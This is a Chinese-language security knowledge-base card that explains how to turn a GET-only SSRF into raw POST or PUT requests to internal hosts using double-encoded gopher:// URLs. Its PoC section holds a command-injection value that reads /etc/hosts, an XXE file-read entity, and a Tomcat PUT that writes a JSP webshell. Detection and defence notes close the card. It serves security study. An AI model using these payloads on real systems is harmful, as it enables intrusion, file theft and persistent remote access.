---
id: web-generic-ssrf-gopher-post-internal-post-endpoint
title: SSRF 经 gopher 构造原始 POST 打内网仅收 POST 的漏洞（命令执行/XXE/Tomcat PUT）
type: scenario
domain: web
path: web/generic/ssrf
technique: ssrf-gopher-raw-post-internal-post-only-vuln
tags:
- ssrf
- gopher
- post
- http-smuggling
- command-injection
- xxe
- tomcat
- webshell
- burp
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-17'
updated: '2026-11-17'
verification:
  verified_by: verifier-V913
  verified_at: '2026-11-17T16:51:12+08:00'
  notes: 已对照9053原文与关键图核对：img28 gopher 格式、img29 POST 原始包(ip=127.0.0.1;cat /etc/hosts)与 Burp「URL-encode all characters」、img30/31 url=gopher://172.72.23.24:80/_ 且载荷为 %25 开头的两次编码、img34/36 XXE POST 到 .25 经 gopher 回显文件内容、img37 PUT /shell.jsp/ 到 .26:8080、img38 返回 201、img39 shell.jsp 执行 cat /etc/hosts，均与卡文一致。dedup：与 gopher-flask-ssti（单一 SSTI 目标）、curl-gopher-loopback-admin（locahost 管理校验）均非同链，属通用「GET-only SSRF→gopher 原始 POST/PUT」方法卡，--force 保留成立；dup-scan.json 无涉及本卡 pair。原文靶场未给受影响版本，cve 为空。未验证点：靶场环境未复现。
url: /docs/web/generic/ssrf/web-generic-ssrf-gopher-post-internal-post-endpoint/
draft: false
kb_aliases:
- SSRF 打内网 POST
- gopher 构造 POST 请求
- SSRF 二次 URL 编码
- gopher 打命令执行
- gopher 打 XXE
- gopher 打 Tomcat PUT
---

## 一句话结论

当 SSRF 入口只能发起 GET/HTTP 请求、而内网目标漏洞只接受 POST（命令执行、XXE、Tomcat CVE-2017-12615 PUT 等）时，把完整的原始 HTTP 请求（请求行+头+空行+body）做两次 URL 编码后拼到 `gopher://<ip>:<port>/_` 后面经 SSRF 发送，即可让服务端代理出任意 POST 请求，直接攻击内网漏洞。

## 原理

- gopher 是任意 TCP 字节流发送器：`gopher://host:port/_<data>` 会把 `<data>` 解码后原样写入 socket。HTTP 是 TCP 上层协议，因此在 data 中放入完整 HTTP 请求文本即可完成任意方法、任意头、任意 body 的请求。
- SSRF 入口若只实现了 GET（例如直接把用户 URL 交给 HTTP 客户端），无法携带 POST body；gopher 绕过这一限制。
- 编码层次：SSRF 参数本身会被 URL 解码一次，gopher data 又会被客户端解码一次，因此 Burp 中需要对抓到的原始请求（含 `\r\n`）执行两次「URL-encode all characters」。若只编码一次，服务端收到的是未解码完全的乱码请求。
- 去掉原始请求的 `Accept-Encoding: gzip, deflate`：否则目标可能返回 gzip 压缩响应，而 gopher/SSRF 链路再解码会得到乱码（双重编码问题），影响回显判断与交互。
- 对目标为 Java/XML 应用时同样适用：XML 声明与实体放在 body 中，POST 到登录/解析接口即可触发 XXE；Tomcat PUT 则把 `PUT /shell.jsp/ HTTP/1.1` 与 JSP 内容作为原始流发送，返回 201 即写入成功。

## 触发条件

- SSRF 入口可控完整 URL 且允许 `gopher://`（curl、PHP fsockopen 等实现支持）；
- 攻击者能从响应/时间差判断请求是否发出与回显；
- 内网存在只收 POST 的漏洞：命令执行表单、XXE 解析接口、Tomcat PUT 上传等；
- 目标端口可从 SSRF 所在主机访问。

## 利用步骤

1. 先正常抓取攻击内网目标时使用的 POST 请求（Burp）。
2. 删除 `Accept-Encoding: gzip, deflate` 行；把 Host 改为内网目标 IP/端口。
3. 在 Burp 中对整个请求（请求行到 body）执行两次「URL-encode all characters」。
4. 拼成 `url=gopher://<内网IP>:<端口>/_<两次编码后的数据>`，作为 SSRF 参数提交（GET 或表单均可）。
5. 观察回显：命令执行返回 `cat /etc/hosts` 内容；XXE 返回实体内容；Tomcat 返回 201，再访问写出的 JSP。
6. 若回显为空，改用时间差/带外（DNS/HTTP）确认。

## PoC

```text
# 命令执行目标：原始 body 中的参数
ip=127.0.0.1;cat /etc/hosts

# 两次 URL 编码后的 gopher 载荷（示意）
url=gopher://172.72.23.24:80/_%25%35%30%25%35%33%25%35%34...

# XXE 目标 body
<!DOCTYPE user [<!ENTITY xxe SYSTEM "file:///etc/hosts">]><user><username>&xxe;</username></user>

# Tomcat PUT
PUT /shell.jsp/ HTTP/1.1
Host: 172.72.23.26:8080
Content-Length: <len>

<% ... JSP webshell ... %>
```

## 变体与关联

- 若 SSRF 支持 dict 协议，可打单条命令的 Redis/端口探测，但不能发送 POST body。
- 与「gopher 构造原始 HTTP 绕过 localhost 管理校验」同一底层原语：本卡侧重把 GET-only SSRF 扩展为对任意内网 POST 漏洞的投递通道。
- 变体：PUT 上传 JSP、SOAP/XML POST、JSON API POST、文件上传 multipart body。

## 检测与防御

- 检测：出站 `gopher://` 请求；同一 SSRF 入口短时间内向内网多端口发送原始 HTTP 请求；内网应用收到来源为 SSRF 主机的异常 POST/PUT。
- 防御：SSRF 出口只允许 http/https 并进行目标 IP 白名单；禁止 gopher/dict/file 协议；内网应用对 PUT/TRACE 等方法禁用；XML 解析禁用外部实体。
